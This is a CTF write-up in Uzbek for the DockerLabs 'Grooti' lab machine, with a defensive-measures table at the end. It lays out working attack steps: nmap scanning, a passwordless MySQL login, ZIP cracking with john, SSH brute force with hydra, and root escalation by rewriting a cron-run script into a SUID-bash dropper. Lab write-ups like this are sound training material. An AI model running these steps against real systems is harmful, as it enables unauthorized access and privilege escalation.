# 🌱 Grooti — CTF | DockerLabs

> _"I'm Grooti, you're... root?"_

[DockerLabs](https://dockerlabs.es/) platformasidagi zaif **Grooti** mashinasi uchun writeup. Dastlabki rekognossirovkadan **root** gacha bo'lgan to'liq yo'l — MySQL mehmon foydalanuvchisi, parol orakuli, buzilgan ZIP, SSH brute force va yoziladigan skriptdan foydalanuvchi root cron orqali.

|  |  |
|---|---|
| **Platforma** | DockerLabs |
| **Qiyinlik** | O'rta |
| **Texnikalar** | Veb-enumeratsiya · Manba kodi tahlili · MySQL mehmon kirishi · Parol orakuli · ZIP buzish (john) · SSH brute force (hydra) · Yoziladigan skript orqali cron privesc |
| **Nishon IP** | `172.17.0.2` |
| **Hujumchi IP** | `172.17.0.1` |

* * *

## 📑 Mundarija

1. [Rekognossirovka](#-1-rekognossirovka)
2. [Veb-enumeratsiya](#-2-veb-enumeratsiya)
3. [MySQL — `rocket` mehmon foydalanuvchisi](#-3-mysql--rocket-mehmon-foydalanuvchisi)
4. [Parol orakuli](#-4-parol-orakuli)
5. [ZIP ni buzish](#-5-zip-ni-buzish)
6. [SSH brute force](#-6-ssh-brute-force)
7. [Imtiyozlarni oshirish — yoziladigan cron skripti](#-7-imtiyozlarni-oshirish--yoziladigan-cron-skripti)
8. [Hujum zanjiri](#-hujum-zanjiri)
9. [Himoya choralari](#-himoya-choralari)
10. [Manbalar](#-manbalar)

* * *

## 🔍 1. Rekognossirovka

Xizmatlarni skanerlashdan boshlaymiz.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap skanerlash](assets/01-nmap.png)

Uchta port ochiq:

- **22/tcp** — OpenSSH 9.6p1
- **80/tcp** — Apache 2.4.58, sarlavha `Grooti's Web`
- **3306/tcp** — MySQL 8.0.42

* * *

## 🌐 2. Veb-enumeratsiya

Veb-sahifa — Groot mavzusidagi **"I AM GROOTI16"** sahifasi, unda uchta havola bor — My Photos, My database, Ship invoices — va o'ziga xos footer: *"I'm Grooti, you're... root?"*.

![Grooti veb-sahifasi](assets/02-website.png)

Havolalar `/imagenes/`, `/documentos/` va `/archives/` ga ishora qiladi. `/imagenes/` ichidagi `README.txt` bizga maslahat beradi:

```
http://172.17.0.2/imagenes/README.txt
```

![imagenes README](assets/03-imagenes-readme.png)

`(password1) Find where to put it ;)` — demak `password1` bu parol; uni qayerda ishlatishni topishimiz kerak. Buni yodda tutamiz.

Asosiy sahifa manba kodida muhim izoh bor:

![manba kodi — Rocket](assets/04-source-rocket.png)

*"Menimcha, Rocket mening ma'lumotlar bazamga kirgan..."* — bu MySQL foydalanuvchisini nomlaydi: **`rocket`**. 3306-port ochiq, shuning uchun uni sinab ko'ramiz.

* * *

## 🗄 3. MySQL — `rocket` mehmon foydalanuvchisi

SSH hali bizda yo'q parolni talab qiladi, shuning uchun ma'lumotlar bazasiga o'tamiz. `root` va `grooti` rad etiladi, lekin **`rocket`** **parolsiz** kiradi:

```bash
mysql -h 172.17.0.2 -P 3306 -u rocket --skip-ssl -p   # shunchaki Enter bosing
```

![rocket sifatida MySQL](assets/05-mysql-rocket.png)

Ma'lumotlar bazasini o'qiymiz:

```sql
show databases;
use files_secret;
show tables;
select * from rutas;
```

![files_secret.rutas](assets/06-mysql-rutas.png)

`rutas` jadvali nomlarni yo'llarga bog'laydi. Qiziqarlisi — `secret → /unprivate/secret`. O'sha yerga o'tamiz.

* * *

## 🛸 4. Parol orakuli

```
http://172.17.0.2/unprivate/secret/
```

![Grooti Terminal](assets/07-terminal-form.png)

"Grooti Terminal Access" — unda *Access message* maydoni va *1 dan 100 gacha raqam* maydoni, hamda "Stream to Groot" tugmasi bor.

![terminal — sinov kiritmasi](assets/08-terminal-whoami.png)

So'rovni Burp'da kuzatsak, u `generate.php` ga `content=<xabar>&number=<N>` ko'rinishida POST qiladi — va javob **fayl yuklab olish** bo'ladi. `number` qaysi `passwordN.txt` faylini qaytarishni tanlaydi. Bu — parol orakuli.

Raqamlarni fuzzing qilsak, aksariyati aldamchi bo'laklar:

![bo'laklar](assets/09-fragments.png)

`password1 → "Buen intento!"`, `password2 → "id"`, `password10 → "yoo"`, `password39 → "wh"` — berk ko'chalar. Lekin `number=3` yo'lni ko'rsatadi:

![burp number=3](assets/10-burp-number3.png)

`password3.txt` quyidagini qaytaradi: *"Igual la fuerza bruta es un recurso..."*

![tarjima](assets/11-translate.png)

Tarjimasi: **"I suppose brute force is one option..."** (Menimcha, brute force bir variant...) — mashina bizga finalda SSH brute force bo'lishini aytmoqda. Bizga faqat wordlist kerak. Bosh sahifada "GROOTI**16**" deyilgandi, shuning uchun **16**-raqamni olamiz:

![burp number=16 → zip](assets/12-burp-number16-zip.png)

`number=16` `password16.zip` ni qaytaradi — matn emas, haqiqiy ZIP fayl.

* * *

## 🔓 5. ZIP ni buzish

ZIP shifrlangan, shuning uchun uni buzamiz:

```bash
zip2john password16.zip > hash.vault
john --wordlist=/usr/share/wordlists/rockyou.txt hash.vault
```

![zip2john + john](assets/13-zip2john-crack.png)

Parol topildi: **`password1`** — aynan `/imagenes/README.txt` bizga 2-bosqichda bergan parol. *"Find where to put it"* (qayerga qo'yishni top) = mana shu yer. Ichida 34 qatorli parollar ro'yxati bor:

```bash
unzip password16.zip   # parol: password1
more password16.txt
```

![wordlist + hydra](assets/14-wordlist-hydra.png)

* * *

## 6. SSH brute force

Bu kichik, maqsadli ro'yxatni hydra bilan SSH ga qarshi ishlatamiz:

```bash
hydra -l grooti -P password16.txt ssh://172.17.0.2
```

![hydra topdi](assets/15-hydra-found.png)

34 ta urinish, bir necha soniyada tugadi. Parol topildi: **`YoSoYgRoOt`** ("Yo soy root" — *men rootman*). `grooti` sifatida SSH orqali kiramiz.

> ⚠ **Muhim tafsilot:** rockyou kabi *katta* ro'yxat bilan SSH ni brute force qilish behuda — SSH ~200 urinish/daqiqa gacha cheklaydi, shuning uchun 14M parol haftalar oladi. Orakul + ZIP ning butun maqsadi bizga **34 so'zli** ro'yxat berish edi, u esa bir zumda tugaydi.

* * *

## 👑 7. Imtiyozlarni oshirish — yoziladigan cron skripti

Avval berk ko'chalar:

```bash
find / -perm -4000 2>/dev/null   # barchasi standart Debian SUID binarylari
sudo -l                           # grooti sudo ishlatolmaydi
```

Ikkala ochiq yo'l ham ataylab yopilgan. `/opt` ga qaraymiz:

```bash
ls -la /opt
more /opt/cleanup.sh        # root:root, ishga tushiradi: bash /tmp/malicious.sh
ls -la /tmp/malicious.sh    # -rwxrw-r-- 1 root grooti  <-- guruhimiz yoza oladi!
```

![cleanup.sh + malicious.sh](assets/16-cleanup-malicious.png)

`/opt/cleanup.sh` — `root:root` (biz tahrir qilolmaymiz) va u faqat bitta ish qiladi: `bash /tmp/malicious.sh`. Ammo `/tmp/malicious.sh` `root:grooti` egaligida, guruh yozish huquqi bilan — va **biz `grooti` guruhidamiz**, shuning uchun uni qayta yoza olamiz. Root cron har daqiqada `cleanup.sh` ni ishga tushiradi (buni `/tmp/mi_log_temporal.log` faylining paydo bo'lib-yo'qolishini kuzatib tasdiqladik).

> ⚠ **Muhim tafsilot:** ishga tushiruvchining (`cleanup.sh` faqat root uchun) himoyalangani, agar u **biz** yoza oladigan faylni bajarsa, hech narsa anglatmaydi. Zaiflik — root jarayoni hujumchi yoza oladigan skriptni ishga tushirishida.

`malicious.sh` ni SUID-bash dropper bilan qayta yozamiz va bir daqiqa kutamiz:

```bash
cat > /tmp/malicious.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
# root cron ishga tushgandan keyin:
/tmp/rootbash -p
whoami
```

![rootbash](assets/17-rootbash.png)

```
# whoami
root
```

Flagni olamiz:

```bash
cd /root && cat grooti.txt
```

![root + flag](assets/18-root-flag.png)

🎉 **Biz root bo'ldik!** Mashina egallab olindi.

* * *

## 🧩 Hujum zanjiri

```
Veb-enum  ──►  manba izohi  ──►  MySQL "rocket" (parolsiz)
                                        │
                                        ▼
                   files_secret.rutas  ──►  /unprivate/secret orakuli
                                        │
                   number=16 ──► password16.zip ──► john ──► wordlist
                                        │
                                        ▼
                 hydra SSH  ──►  grooti : YoSoYgRoOt
                                        │
         yoziladigan /tmp/malicious.sh (root cron)  ──►  SUID rootbash
                                        │
                                        ▼
                                   🏁 ROOT
```

* * *

## 🛡 Himoya choralari

| Kamchilik | Tavsiya |
|---|---|
| Veb fayllarda / manba kodida oshkor bo'lgan parollar | Parol yoki maslahatlarni hech qachon veb orqali kiriladigan fayllarda yoki HTML izohlarida saqlamang |
| Parolsiz, tarmoqqa ochiq MySQL foydalanuvchisi | Kuchli parol talab qiling; 3306 ni ochiq qoldirmang; mehmon/anonim foydalanuvchilarni o'chiring |
| Ixtiyoriy fayl qaytaruvchi parol orakuli | Parametrlarni validatsiya va whitelist qiling; raqam to'g'ridan-to'g'ri diskdagi faylga bog'lanmasin |
| Brute force orqali topiladigan zaif SSH paroli | Kuchli parol, rate-limiting / fail2ban va kalit asosidagi autentifikatsiyani joriy qiling |
| Guruh-yoziladigan skriptni bajaruvchi root cron | Root ishga tushiradigan skriptlar (va ular chaqiradigan hamma narsa) boshqa foydalanuvchilar tomonidan yozilmaydigan bo'lishi kerak |

* * *

## 📚 Manbalar

- [GTFOBins](https://gtfobins.github.io/)
- [DockerLabs](https://dockerlabs.es/)
